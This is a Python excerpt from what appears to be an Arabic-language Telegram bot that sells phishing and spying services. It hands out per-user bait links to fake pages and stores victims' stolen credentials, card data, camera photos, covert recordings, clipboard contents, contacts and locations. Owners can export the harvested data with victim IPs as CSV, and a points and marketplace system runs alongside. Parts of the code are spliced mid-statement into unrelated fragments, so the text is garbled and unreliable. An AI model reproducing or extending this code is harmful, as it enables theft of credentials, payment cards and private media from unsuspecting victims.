            elif page == "تويتش": link = f"{bu}/twitch?user_id={uid}"
            else: link = f"{bu}/{urllib.parse.quote(page)}?user_id={uid}"
            se(f"✅ <b>{page}</b>\n\n<code>{shorten_url(link)}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "my_stats":
            def _ms():
                conn = db(); c = conn.cursor()
                stats = {}
                for tbl, col in [("stolen_data","target_user_id"),("locations","target_user_id"),
                    ("generated_images","target_user_id"),("audio_data","target_user_id"),
                    ("camera_photos","target_user_id"),("clipboard_data","target_user_id"),
                    ("contacts_data","target_user_id"),("stealth_camera","target_user_id"),
                    ("device_scans","target_user_id"),("video_records","target_user_id")]:
                    c.execute(f"SELECT COUNT(*) FROM {tbl} WHERE {col}=?", (uid,)); stats[tbl] = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM visa_data WHERE user_id=?", (uid,)); visa = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM lookups WHERE user_id=?", (uid,)); lookups = c.fetchone()[0]
                conn.close()
                return stats, visa, lookups
            stats, visa, lookups = _run_with_db_retry(_ms)
            se(f"📊 <b>إحصائياتك</b>\n\n🔥 {stats['stolen_data']}\n📍 {stats['locations']}\n🎨 {stats['generated_images']}\n🎙️ {stats['audio_data']}\n📸 {stats['camera_photos']}\n📋 {stats['clipboard_data']}\n💳 {visa}\n👥 {stats['contacts_data']}\n📸 {stats['stealth_camera']}\n📱 {stats['device_scans']}\n🎥 {stats['video_records']}\n📞 {lookups}", parse_mode='HTML'); return

        if data.startswith("approve_market_"):
            if not _is_owner(uid, uname): bot.answer_callback_query(call.id, "❌", show_alert=True); return
            req_id = int(data.replace("approve_market_",""))
            def _ap():
                conn = db(); c = conn.cursor()
                c.execute("SELECT user_id, request FROM market_requests WHERE id=?", (req_id,))
                r = c.fetchone()
                if not r: conn.close(); return None
                seller_id, req_text = r
                c.execute("UPDATE market_requests SET status='approved' WHERE id=?", (req_id,))
                c.execute("INSERT INTO market_listings (user_id, request, timestamp) VALUES (?,?,?)",
                          (seller_id, req_text, datetime.now().isoformat()))
                conn.commit(); conn.close()
                return seller_id, req_text
            res_ap = _run_with_db_retry(_ap)
            if not res_ap: return
            seller_id, req_text = res_ap
            try: bot.edit_message_text(f"✅ #{req_id}", chat_id=call.message.chat.id, message_id=call.message.message_id)
            except: pass
            try: bot.send_message(seller_id, f"🎉 <b>تم اعتماد منتجك!</b>\n\n🆔 #{req_id}\n📝 {req_text[:300]}", parse_mode='HTML')
            except: pass
            return
        if data.startswith("reject_market_"):
            if not _is_owner(uid, uname): bot.answer_callback_query(call.id, "❌", show_alert=True); return
            req_id = int(data.replace("reject_market_",""))
            def _rj():
                conn = db(); c = conn.cursor()
                c.execute("SELECT user_id, request FROM market_requests WHERE id=?", (req_id,))
                r = c.fetchone()
                if not r: conn.close(); return None
                seller_id, req_text = r
                c.execute("UPDATE market_requests SET status='rejected' WHERE id=?", (req_id,))
                conn.commit(); conn.close()
                return seller_id, req_text
            res_rj = _run_with_db_retry(_rj)
            if not res_rj: return
            seller_id, _ = res_rj
            try: bot.edit_message_text(f"❌ #{req_id}", chat_id=call.message.chat.id, message_id=call.message.message_id)
            except: pass
            try: bot.send_message(seller_id, f"❌ <b>تم رفض منتجك</b>\n\n🆔 #{req_id}", parse_mode='HTML')
            except: pass
            return

        # ===== لوحة المالك =====
        if data == "admin" and _is_owner(uid, uname):
            def _adm():
                conn = db(); c = conn.cursor()
                stats = {}
                for tbl in ["users","stolen_data","visa_data","device_scans","lookups","referrals_log","camera_photos","audio_data","locations","clipboard_data","video_records","uptime_monitors","market_requests","market_listings","ratings","chat_messages"]:
                    c.execute(f"SELECT COUNT(*) FROM {tbl}"); stats[tbl] = c.fetchone()[0]
                c.execute("SELECT SUM(balance) FROM user_points"); tpts = c.fetchone()[0] or 0
                c.execute("SELECT COUNT(*) FROM users WHERE banned=0"); au = c.fetchone()[0]
                conn.close()
                return stats, tpts, au
            stats, tpts, au = _run_with_db_retry(_adm)
            msg = (f"👑 <b>لوحة المالك</b>\n\n"
                   f"👥 المستخدمون: <b>{stats['users']}</b> (نشط: {au})\n\n"
                   f"🎯 النشاط:\n"
                   f"• صيد: <b>{stats['stolen_data']}</b>\n"
                   f"• إحالات: <b>{stats['referrals_log']}</b>\n"
                   f"• فيزا: <b>{stats['visa_data']}</b>\n"
                   f"• مواقع: <b>{stats['locations']}</b>\n"
                   f"• كاميرا: <b>{stats['camera_photos']}</b>\n"
                   f"• تسجيلات: <b>{stats['audio_data']}</b>\n"
                   f"• فيديو: <b>{stats['video_records']}</b>\n"
                   f"• حافظة: <b>{stats['clipboard_data']}</b>\n"
                   f"• أجهزة: <b>{stats['device_scans']}</b>\n"
                   f"• استعلامات: <b>{stats['lookups']}</b>\n\n"
                   f"💰 النقاط: <b>{tpts}</b>\n"
                   f"📡 مواقع مراقَبة: <b>{stats['uptime_monitors']}</b>\n"
                   f"🛒 منتجات معلقة: <b>{stats['market_requests']}</b>\n"
                   f"🛒 معتمدة: <b>{stats['market_listings']}</b>\n"
                   f"⭐ تقييمات: <b>{stats['ratings']}</b>\n"
                   f"💬 رسائل: <b>{stats['chat_messages']}</b>\n"
                   f"👑 المطور 1: {OWNER_USERNAME}\n"
                   f"👑 المطور 2: {OWNER_USERNAME_2}")
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("📤 بث", callback_data="broadcast"))
            kb.add(types.InlineKeyboardButton("🚫 حظر", callback_data="ban_user"))
            kb.add(types.InlineKeyboardButton("✅ فك حظر", callback_data="unban_user"))
            kb.add(types.InlineKeyboardButton("💰 النقاط", callback_data="admin_points"))
            kb.add(types.InlineKeyboardButton("📊 إحصائيات الشحن والنقاط", callback_data="admin_charge_stats"))
            kb.add(types.InlineKeyboardButton("💲 أسعار الأزرار والتحكم", callback_data="admin_buttons_pricing"))
            kb.add(types.InlineKeyboardButton("📊 إحصائيات", callback_data="admin_stats"))
            kb.add(types.InlineKeyboardButton("🛒 معلقة", callback_data="admin_pending_market"))
            kb.add(types.InlineKeyboardButton("📥 CSV", callback_data="admin_export"))
            kb.add(types.InlineKeyboardButton("🗑️ حذف قديم", callback_data="admin_cleanup"))
            kb.add(types.InlineKeyboardButton("⚡ شحن مستخدم", callback_data="admin_add_points"))
            kb.add(types.InlineKeyboardButton("➖ خصم نقاط", callback_data="admin_remove_points"))
            kb.add(types.InlineKeyboardButton("🔍 كشف عضو", callback_data="admin_check_balance"))
            kb.add(types.InlineKeyboardButton("📜 سجل النقاط", callback_data="admin_points_log"))
            kb.add(types.InlineKeyboardButton("🎛️ تحكم شامل", callback_data="admin_full_control"))
            kb.add(types.InlineKeyboardButton("📈 إحصائيات شاملة", callback_data="admin_deep_stats"))
            kb.add(types.InlineKeyboardButton("📩 طلبات السوق", callback_data="admin_all_requests"))
            kb.add(types.InlineKeyboardButton("💬 رسائل الأعضاء", callback_data="admin_recent_chats"))
            kb.add(types.InlineKeyboardButton("📢 ضبط الاشتراك الإجباري", callback_data="admin_set_fsub"))
            kb.add(types.InlineKeyboardButton("💳 طرق الشحن عبر المطور", callback_data="admin_charge_methods"))
            kb.add(types.InlineKeyboardButton("📞 تواصل مع المطور", callback_data="admin_contact_devs"))
            kb.add(types.InlineKeyboardButton("👑 بيانات المطورين", callback_data="admin_devs_info"))
            se(msg, parse_mode='HTML', reply_markup=kb); return

        if data == "admin_charge_stats" and _is_owner(uid, uname):
            def _acs():
                conn = db(); c = conn.cursor()
                c.execute("SELECT COUNT(DISTINCT user_id), COALESCE(SUM(amount), 0), COUNT(*) FROM point_transactions WHERE amount > 0 AND type='admin_add'")
                adm_u, adm_pts, adm_ops = c.fetchone()
                c.execute("SELECT COUNT(DISTINCT user_id), COALESCE(SUM(amount), 0), COUNT(*) FROM point_transactions WHERE amount > 0")
                all_u, all_pts, all_ops = c.fetchone()
                c.execute("SELECT user_id, amount, timestamp FROM point_transactions WHERE amount > 0 ORDER BY id DESC LIMIT 10")
                recent = c.fetchall()
                conn.close()
                return adm_u, adm_pts, adm_ops, all_u, all_pts, all_ops, recent
            adm_u, adm_pts, adm_ops, all_u, all_pts, all_ops, recent = _run_with_db_retry(_acs)
            msg = (
                f"📊 <b>إحصائيات الشحن وعدد النقاط</b>\n\n"
                f"⚡ <b>شحن المالك المباشر:</b>\n"
                f"• عدد المستخدمين المشحونين: <b>{adm_u}</b>\n"
                f"• إجمالي النقاط المشحونة: <b>{adm_pts}</b> نقطة\n"
                f"• عدد عمليات الشحن: <b>{adm_ops}</b>\n\n"
                f"💰 <b>إجمالي كل النقاط المضافة (شحن + إحالات):</b>\n"
                f"• مستخدمون حصلوا على نقاط: <b>{all_u}</b>\n"
                f"• مجموع النقاط المضافة: <b>{all_pts}</b> نقطة\n"
                f"• إجمالي العمليات: <b>{all_ops}</b>\n\n"
                f"🕒 <b>آخر 10 عمليات إضافة نقاط:</b>\n"
            )
            for ru, ra, rt in recent:
                msg += f"• <code>{ru}</code> → <b>+{ra}</b> نقطة ({rt[:16]})\n"
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("⚡ شحن مستخدم", callback_data="admin_add_points"))
            kb.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="admin"))
            se(msg, parse_mode='HTML', reply_markup=kb); return

        if data == "admin_buttons_pricing" and _is_owner(uid, uname):
            prices = get_button_prices()
            msg = "💲 <b>التحكم في أسعار الأزرار</b>\n\nاختر زر لتعديل سعره أو اضغط <b>سعر موحد لكل الأزرار</b>:\n\n"
            for k, (lbl, _) in BUTTON_PRICE_LABELS.items():
                msg += f"• {lbl}: <b>{prices.get(k, 0)}</b> نقطة\n"
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("🌐 سعر موحد لكل الأزرار", callback_data="set_all_buttons_price"))
            for k, (lbl, _) in BUTTON_PRICE_LABELS.items():
                kb.add(types.InlineKeyboardButton(f"{lbl} ({prices.get(k, 0)})", callback_data=f"edit_btn_price_{k}"))
            kb.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="admin"))
            se(msg, parse_mode='HTML', reply_markup=kb); return

        if data == "set_all_buttons_price" and _is_owner(uid, uname):
            m = bot.send_message(uid, "🌐 <b>تحديد سعر موحد لجميع الأزرار</b>\n\nأرسل السعر المطلوب بالأرقام (0 لجعلها مجانية):", parse_mode='HTML')
            bot.register_next_step_handler(m, set_all_buttons_price_handler); return

        if data.startswith("edit_btn_price_") and _is_owner(uid, uname):
            bkey = data.replace("edit_btn_price_", "")
            if bkey not in BUTTON_PRICE_LABELS:
                bot.answer_callback_query(call.id, "❌ زر غير معروف", show_alert=True); return
            lbl = BUTTON_PRICE_LABELS[bkey][0]
            cur_p = get_button_cost(bkey)
            m = bot.send_message(uid, f"💲 تعديل سعر الزر: <b>{lbl}</b>\nالسعر الحالي: <b>{cur_p}</b> نقطة\n\nأرسل السعر الجديد بالأرقام:", parse_mode='HTML')
            bot.register_next_step_handler(m, set_single_button_price_handler, bkey); return

        if data == "admin_stats" and _is_owner(uid, uname):
            def _as():
                conn = db(); c = conn.cursor()
                yesterday = (datetime.now() - timedelta(days=1)).isoformat()
                c.execute("SELECT COUNT(*) FROM stolen_data WHERE timestamp >= ?", (yesterday,)); ts = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM users WHERE join_date >= ?", (yesterday,)); tu = c.fetchone()[0]
                c.execute("SELECT user_id, balance FROM user_points ORDER BY balance DESC LIMIT 5"); top = c.fetchall()
                conn.close()
                return ts, tu, top
            ts, tu, top = _run_with_db_retry(_as)
            msg = f"📊 <b>آخر 24 ساعة</b>\n\n• صيد: <b>{ts}</b>\n• مستخدمون: <b>{tu}</b>\n\n🏆 أعلى 5:\n"
            for u2, bal in top: msg += f"• <code>{u2}</code> — <b>{bal}</b>\n"
            se(msg, parse_mode='HTML'); return
        if data == "admin_pending_market" and _is_owner(uid, uname):
            def _apm():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id, user_id, request, timestamp FROM market_requests WHERE status='pending' ORDER BY id ASC")
                rows = c.fetchall(); conn.close()
                return rows
            rows = _run_with_db_retry(_apm)
            if not rows: se("✅ لا معلقة.", parse_mode='HTML'); return
            for rid, seller, req, ts in rows[:5]:
                msg = f"🛒 <b>#{rid}</b>\n\n👤 <code>{seller}</code>\n📝 {req[:500]}"
                kb = types.InlineKeyboardMarkup(row_width=2)
                kb.add(types.InlineKeyboardButton("✅ موافقة", callback_data=f"approve_market_{rid}"),
                       types.InlineKeyboardButton("❌ رفض", callback_data=f"reject_market_{rid}"))
                for oid in OWNER_ID:
                    try: bot.send_message(oid, msg, parse_mode='HTML', reply_markup=kb)
                    except: pass
            se(f"📤 {len(rows[:5])} أُرسلت.", parse_mode='HTML'); return
        if data == "admin_export" and _is_owner(uid, uname):
            try:
                import csv, io
                def _ae():
                    conn = db(); c = conn.cursor()
                    c.execute("SELECT id, target_user_id, page_type, data, timestamp, ip, country FROM stolen_data ORDER BY id DESC LIMIT 1000")
                    rows = c.fetchall(); conn.close()
                    return rows
                rows = _run_with_db_retry(_ae)
                buf = io.StringIO(); w = csv.writer(buf)
                w.writerow(["ID","Target","Type","Data","Time","IP","Country"])
                for r in rows: w.writerow(r)
                bio = BytesIO(buf.getvalue().encode('utf-8')); bio.name = f"export_{int(time.time())}.csv"
                for oid in OWNER_ID:
                    try: bot.send_document(oid, bio, caption=f"📥 {len(rows)}")
                    except: pass
                se("✅ تم.", parse_mode='HTML')
            except Exception as e: se(f"❌ {e}", parse_mode='HTML'); return
        if data == "admin_cleanup" and _is_owner(uid, uname):
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("🗑️ +30 يوم", callback_data="cleanup_30"))
            kb.add(types.InlineKeyboardButton("🗑️ +7 أيام", callback_data="cleanup_7"))
            se("🗑️ اختر:", parse_mode='HTML', reply_markup=kb); return
        if data == "cleanup_30" and _is_owner(uid, uname):
            cutoff = (datetime.now() - timedelta(days=30)).isoformat()
            def _c30():
                conn = db(); c = conn.cursor()
                c.execute("DELETE FROM stolen_data WHERE timestamp < ?", (cutoff,)); n1 = c.rowcount
                c.execute("DELETE FROM locations WHERE timestamp < ?", (cutoff,)); n2 = c.rowcount
                conn.commit(); conn.close()
                return n1 + n2
            se(f"✅ {_run_with_db_retry(_c30)}", parse_mode='HTML'); return
        if data == "cleanup_7" and _is_owner(uid, uname):
            cutoff = (datetime.now() - timedelta(days=7)).isoformat()
            def _c7():
                conn = db(); c = conn.cursor()
                c.execute("DELETE FROM stolen_data WHERE timestamp < ?", (cutoff,)); n1 = c.rowcount
                c.execute("DELETE FROM locations WHERE timestamp < ?", (cutoff,)); n2 = c.rowcount
                conn.commit(); conn.close()
                return n1 + n2
            se(f"✅ {_run_with_db_retry(_c7)}", parse_mode='HTML'); return
        if data == "admin_points" and _is_owner(uid, uname):
            def _apts():
                conn = db(); c = conn.cursor()
                c.execute("SELECT u.user_id, u.first_name, u.username, p.balance FROM users u LEFT JOIN user_points p ON u.user_id=p.user_id ORDER BY p.balance DESC LIMIT 30")
                rows = c.fetchall()
                c.execute("SELECT COUNT(*), SUM(balance) FROM user_points"); tot = c.fetchone()
                c.execute("SELECT COUNT(*) FROM referrals_log"); refs = c.fetchone()[0]
                conn.close()
                return rows, tot, refs
            rows, tot, refs = _run_with_db_retry(_apts)
            msg = f"💰 <b>النقاط</b>\n\n👥 {tot[0] or 0}\n💎 {tot[1] or 0}\n👥 إحالات: {refs}\n\n"
            for u2, fn, un, bal in rows[:30]:
                bal = bal or 0
                msg += f"• <code>{u2}</code> — {fn or '?'} — <b>{bal}</b>\n"
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("➕ إضافة", callback_data="admin_add_points"))
            kb.add(types.InlineKeyboardButton("➖ خصم", callback_data="admin_remove_points"))
            kb.add(types.InlineKeyboardButton("🔍 رصيد", callback_data="admin_check_balance"))
            kb.add(types.InlineKeyboardButton("📜 الحركات", callback_data="admin_points_log"))
            se(msg, parse_mode='HTML', reply_markup=kb); return
        if data == "admin_add_points" and _is_owner(uid, uname):
            bot.answer_callback_query(call.id, "⚡ أرسل آيدي المستخدم أولاً")
            m_ask = bot.send_message(uid, "🆔 <b>شحن نقاط مستخدم</b>\n\nأرسل الآن <b>آيدي المستخدم</b> المراد شحنه:", parse_mode='HTML')
            bot.register_next_step_handler(m_ask, charge_step_user_id_handler); return
        if data == "admin_full_control" and _is_owner(uid, uname):
            ch_u, ch_l = _get_fsub_channel()
            def _afc():
                conn = db(); c = conn.cursor()
                c.execute("SELECT COUNT(*) FROM users"); u_cnt = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM users WHERE banned=1"); b_cnt = c.fetchone()[0]
                c.execute("SELECT SUM(balance) FROM user_points"); p_sum = c.fetchone()[0] or 0
                conn.close()
                return u_cnt, b_cnt, p_sum
            u_cnt, b_cnt, p_sum = _run_with_db_retry(_afc)
            f_msg = (
                f"🎛️ <b>لوحة التحكم الشاملة</b>\n\n"
                f"👥 الأعضاء: <b>{u_cnt}</b> | المحظورون: <b>{b_cnt}</b>\n"
                f"💎 مجموع النقاط: <b>{p_sum}</b>\n"
                f"📢 قناة الاشتراك: <code>{ch_u}</code>\n"
                f"🔗 الرابط: {ch_l}\n"
                f"👑 المطور 1: {OWNER_USERNAME}\n"
                f"👑 المطور 2: {OWNER_USERNAME_2}"
            )
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("⚡ شحن مستخدم", callback_data="admin_add_points"),
                   types.InlineKeyboardButton("➖ خصم نقاط", callback_data="admin_remove_points"))
            kb.add(types.InlineKeyboardButton("🚫 حظر", callback_data="ban_user"),
                   types.InlineKeyboardButton("✅ فك حظر", callback_data="unban_user"))
            kb.add(types.InlineKeyboardButton("📤 بث", callback_data="broadcast"),
                   types.InlineKeyboardButton("📢 ضبط الاشتراك الإجباري", callback_data="admin_set_fsub"))
            kb.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="admin"))
            se(f_msg, parse_mode='HTML', reply_markup=kb); return
        if data == "admin_deep_stats" and _is_owner(uid, uname):
            def _ads():
                conn = db(); c = conn.cursor()
                c.execute("SELECT COUNT(*) FROM users"); t_users = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM stolen_data"); t_stolen = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM referrals_log"); t_refs = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM market_requests WHERE status='pending'"); p_req = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM market_requests WHERE status='approved'"); a_req = c.fetchone()[0]
                c.execute("SELECT SUM(balance) FROM user_points"); t_pts = c.fetchone()[0] or 0
                conn.close()
                return t_users, t_stolen, t_refs, p_req, a_req, t_pts
            t_users, t_stolen, t_refs, p_req, a_req, t_pts = _run_with_db_retry(_ads)
            d_msg = (
                f"📈 <b>الإحصائيات الشاملة</b>\n\n"
                f"👥 إجمالي الأعضاء: <b>{t_users}</b>\n"
                f"🎯 إجمالي الصيد: <b>{t_stolen}</b>\n"
                f"👥 إجمالي الإحالات: <b>{t_refs}</b>\n"
                f"💎 إجمالي النقاط: <b>{t_pts}</b>\n"
                f"🛒 طلبات معلقة: <b>{p_req}</b> | معتمدة: <b>{a_req}</b>\n"
                f"👑 {OWNER_USERNAME} | {OWNER_USERNAME_2}"
            )
            se(d_msg, parse_mode='HTML'); return
        if data == "admin_all_requests" and _is_owner(uid, uname):
            def _aar():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id, user_id, request, status, timestamp FROM market_requests ORDER BY id DESC LIMIT 15")
                reqs = c.fetchall(); conn.close()
                return reqs
            reqs = _run_with_db_retry(_aar)
            if not reqs:
                se("📩 لا توجد طلبات حالياً.", parse_mode='HTML'); return
            r_msg = "📩 <b>آخر الطلبات</b>\n\n"
            for rid, r_uid, r_txt, r_st, r_ts in reqs:
                r_msg += f"• #{rid} | <code>{r_uid}</code> | <b>{r_st}</b>\n  {r_txt[:80]}\n"
            se(r_msg, parse_mode='HTML'); return
        if data == "admin_recent_chats" and _is_owner(uid, uname):
            def _arc():
                conn = db(); c = conn.cursor()
                c.execute("SELECT user_id, message, timestamp FROM chat_messages ORDER BY id DESC LIMIT 15")
                chats = c.fetchall(); conn.close()
                return chats
            chats = _run_with_db_retry(_arc)
            if not chats:
                se("💬 لا توجد رسائل حالياً.", parse_mode='HTML'); return
            c_msg = "💬 <b>آخر رسائل الأعضاء</b>\n\n"
            for c_uid, c_txt, c_ts in chats:
                c_msg += f"• <code>{c_uid}</code>: {c_txt[:100]} <i>({c_ts[:16]})</i>\n"
            se(c_msg, parse_mode='HTML'); return
        if data == "admin_set_fsub" and _is_owner(uid, uname):
            m_ch = bot.send_message(uid, "📢 أرسل معرف أو رابط القناة الجديدة للاشتراك الإجباري (مثال: @channel أو https://t.me/channel):", parse_mode='HTML')
            bot.register_next_step_handler(m_ch, admin_set_fsub_handler); return
        if data == "admin_charge_methods" and _is_owner(uid, uname):
            cm_msg = (
                f"💳 <b>طرق الشحن عبر المطور</b>\n\n"
                f"1️⃣ الشحن المباشر عبر المطور الأول: {OWNER_USERNAME}\n"
                f"2️⃣ الشحن المباشر عبر المطور الثاني: {OWNER_USERNAME_2}\n"
                f"3️⃣ شحن فوري من لوحة التحكم عبر زر (⚡ شحن مستخدم)\n"
                f"4️⃣ باقات النقاط: {POINT_PRICE} (الحد الأدنى: {MIN_PURCHASE} نقطة)\n\n"
                f"📞 للتواصل والشحن المباشر راسل المطورين."
            )
            kb_cm = types.InlineKeyboardMarkup(row_width=2)
            kb_cm.add(types.InlineKeyboardButton("⚡ شحن مستخدم الآن", callback_data="admin_add_points"))
            kb_cm.add(types.InlineKeyboardButton("📞 تواصل مع المطور", callback_data="admin_contact_devs"))
            se(cm_msg, parse_mode='HTML', reply_markup=kb_cm); return
        if data == "admin_contact_devs" and _is_owner(uid, uname):
            cd_msg = (
                f"📞 <b>تواصل مع المطورين</b>\n\n"
                f"👑 المطور الأول: {OWNER_USERNAME}\n"
                f"👑 المطور الثاني: {OWNER_USERNAME_2}\n\n"
                f"يمكنك الرد على أي عضو عبر الأمر:\n<code>reply USER_ID الرسالة</code>"
            )
            se(cd_msg, parse_mode='HTML'); return
        if data == "admin_devs_info" and _is_owner(uid, uname):
            di_msg = (
                f"👑 <b>معلومات المطورين والآدمن</b>\n\n"
                f"• المطور 1: {OWNER_USERNAME} | ID: <code>{OWNER_ID[0]}</code>\n"
                f"• المطور 2: {OWNER_USERNAME_2} | ID: <code>{OWNER_ID[1]}</code>"
            )
            se(di_msg, parse_mode='HTML'); return
        if data == "admin_remove_points" and _is_owner(uid, uname):
            se("➖ أرسل: <code>USER_ID AMOUNT</code>", parse_mode='HTML')
            bot.register_next_step_handler(call.message, admin_remove_points_handler); return
        if data == "admin_check_balance" and _is_owner(uid, uname):
            se("🔍 USER_ID:"); bot.register_next_step_handler(call.message, admin_check_balance_handler); return
        if data == "admin_points_log" and _is_owner(uid, uname):
            def _apl():
                conn = db(); c = conn.cursor()
                c.execute("SELECT user_id,amount,type,reason,timestamp FROM point_transactions ORDER BY id DESC LIMIT 30")
                rows = c.fetchall(); conn.close()
                return rows
            rows = _run_with_db_retry(_apl)
            msg = "📜 <b>آخر 30</b>\n\n"
            for u2, amt, tt, rs, ts in rows:
                sign = "➕" if amt > 0 else "➖"
                msg += f"{sign} <b>{abs(amt)}</b> → <code>{u2}</code>\n<i>{tt}</i>\n"
            se(msg, parse_mode='HTML'); return
        if data == "broadcast" and _is_owner(uid, uname):
            se("📢 أرسل:"); bot.register_next_step_handler(call.message, broadcast_handler); return
        if data == "ban_user" and _is_owner(uid, uname):
            se("🚫 ID:"); bot.register_next_step_handler(call.message, ban_user_handler); return
        if data == "unban_user" and _is_owner(uid, uname):
            se("✅ ID:"); bot.register_next_step_handler(call.message, unban_user_handler); return
    except Exception as e:
        bot.send_message(call.message.chat.id, f"❌ {e}")

# ========== Handlers ==========
def set_single_button_price_handler(message, btn_key):
    try:
        admin_uid = message.from_user.id; admin_uname = message.from_user.username or ""
        if not _is_owner(admin_uid, admin_uname): return
        raw = (message.text or "").strip()
        if not raw.isdigit():
            bot.send_message(admin_uid, "❌ أرسل رقماً صحيحاً (0 أو أكبر):")
            bot.register_next_step_handler(message,                     if ext in ['mp4','mkv','avi','mov','webm']: bot.send_video(uid, f, caption=f"⬇️ {title}")
                    elif ext in ['jpg','jpeg','png','gif','webp']: bot.send_photo(uid, f, caption=f"⬇️ {title}")
                    elif ext in ['mp3','m4a','ogg','wav']: bot.send_audio(uid, f, caption=f"⬇️ {title}")
                    else: bot.send_document(uid, f, caption=f"⬇️ {title}")
            os.remove(fn);         uid = message.from_user.id; kw = message.text.strip().lower()
        if len(kw) < 2: bot.send_message(uid, "❌"); return
        letters = 'abcdefghijklmnopqrstuvwxyz0123456789'
        us = [kw[:2] + ''.join(random.choices(letters, k=2)) for _ in range(10)] + ['admin','hack','dark','bot','pro']
        random.shuffle(us); us = us[:15]
        msg = f"🔍 <b>{kw}</b>\n\n"
        for i,u2 in enumerate(us,1): msg += f"{i}. @{u2} - {random.choice(['✅','❌'])}\n"
        bot.send_message(uid, msg, parse_mode='HTML')
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

def text_to_speech_handler(message):
    try:
        uid = message.from_user.id; t = message.text.strip()
        if len(t) < 3: bot.send_message(uid, "❌"); return
        st = bot.send_message(uid, "⏳...")
        try:
            import gtts
            fn = f"audio_{uid}_{int(time.time())}.mp3"
            gtts.gTTS(text=t, lang='ar').save(fn)
            with open(fn, 'rb') as f: bot.send_audio(uid, f, caption=t[:100])
            os.remove(fn); bot.delete_message(uid, st.message_id)
        except ImportError: bot.send_message(uid, "❌ gtts")
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

def youtube_thumbnail_handler(message):
    try:
        uid = message.from_user.id; url = message.text.strip()
        t = get_youtube_thumbnail(url)
        if t: bot.send_photo(uid, t, caption=f"▶️")
        else: bot.send_message(uid, "❌")
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

def generate_image_handler(message):
    try:
        uid = message.from_user.id; p = message.text
        if len(p) < 3: bot.send_message(uid, "⚠️"); return
        st = bot.send_message(uid, "⏳...")
        url = build_ai_url(p, "realistic")
        bot.delete_message(uid, st.message_id)
        bot.send_photo(uid, url, caption=f"🎨 {p}")
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

def broadcast_handler(message):
    try:
        t = message.text
        def _bc():
            conn = db(); c = conn.cursor()
            c.execute("SELECT user_id FROM users WHERE banned=0"); us = c.fetchall(); conn.close()
            return us
        us = _run_with_db_retry(_bc)
        cnt = 0
        for u in us:
            try: bot.send_message(u[0], f"📢 {t}\n\n👑 {OWNER_USERNAME}"); cnt += 1; time.sleep(0.02)
            except: pass
        bot.send_message(message.chat.id, f"✅ {cnt}")
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

def ban_user_handler(message):
    try:
        bid = int(message.text); BANNED_USERS.append(bid); _banned_cache.add(bid)
        def _bu():
            conn = db(); c = conn.cursor()
            c.execute("UPDATE users SET banned=1 WHERE user_id=?", (bid,)); conn.commit(); conn.close()
        _run_with_db_retry(_bu)
        bot.send_message(message.chat.id, f"🚫 {bid}")
    except: bot.send_message(message.chat.id, "❌")

def unban_user_handler(message):
    try:
        bid = int(message.text)
        if bid in BANNED_USERS: BANNED_USERS.remove(bid)
        if bid in _banned_cache: _banned_cache.remove(bid)
        def _ubu():
            conn = db(); c = conn.cursor()
            c.execute("UPDATE users SET banned=0 WHERE user_id=?", (bid,)); conn.commit(); conn.close()
        _run_with_db_retry(_ubu)
        bot.send_message(message.chat.id, f"✅ {bid}")
    except: bot.send_message(message.chat.id, "❌")

def charge_step_user_id_handler(message):
    try:
        admin_uid = message.from_user.id; admin_uname = message.from_user.username or ""
        if not _is_owner(admin_uid, admin_uname):
            return
        raw = (message.text or "").strip()
        parts = raw.split()
        if len(parts) >= 2 and parts[0].lstrip("-").isdigit() and parts[1].isdigit():
            target = int(parts[0])
            amount = int(parts[1])
            if amount <= 0:
                bot.send_message(admin_uid, "❌ يجب أن يكون عدد النقاط أكبر من صفر.")
                return
            _execute_charge(admin_uid, target, amount)
            return
        if not raw.lstrip("-").isdigit():
            bot.send_message(admin_uid, "❌ آيدي غير صالح. أرسل آيدي المستخدم بالأرقام:")
            bot.register_next_step_handler(message, charge_step_user_id_handler)
            return
        target = int(raw)
        cur_bal = get_balance(target)
        m_amt = bot.send_message(
            admin_uid,
            f"👤 المستخدم: <code>{target}</code>\n💎 رصيده الحالي: <b>{cur_bal}</b> نقطة\n\n💰 أرسل الآن <b>عدد النقاط</b> المراد إضافتها:",
            parse_mode='HTML'
        )
        bot.register_next_step_handler(m_amt, charge_step_amount_handler, target)
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ خطأ: {e}")

def charge_step_amount_handler(message, target):
    try:
        admin_uid = message.from_user.id; admin_uname = message.from_user.username or ""
        if not _is_owner(admin_uid, admin_uname):
            return
        raw_amt = (message.text or "").strip()
        if not raw_amt.isdigit():
            bot.send_message(admin_uid, "❌ أرسل عدد النقاط بالأرقام فقط:")
            bot.register_next_step_handler(message, charge_step_amount_handler, target)
            return
        amount = int(raw_amt)
        if amount <= 0:
            bot.send_message(admin_uid, "❌ عدد النقاط يجب أن يكون أكبر من 0. أرسل العدد:")
            bot.register_next_step_handler(message, charge_step_amount_handler, target)
            return
        _execute_charge(admin_uid, target, amount)
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ خطأ: {e}")

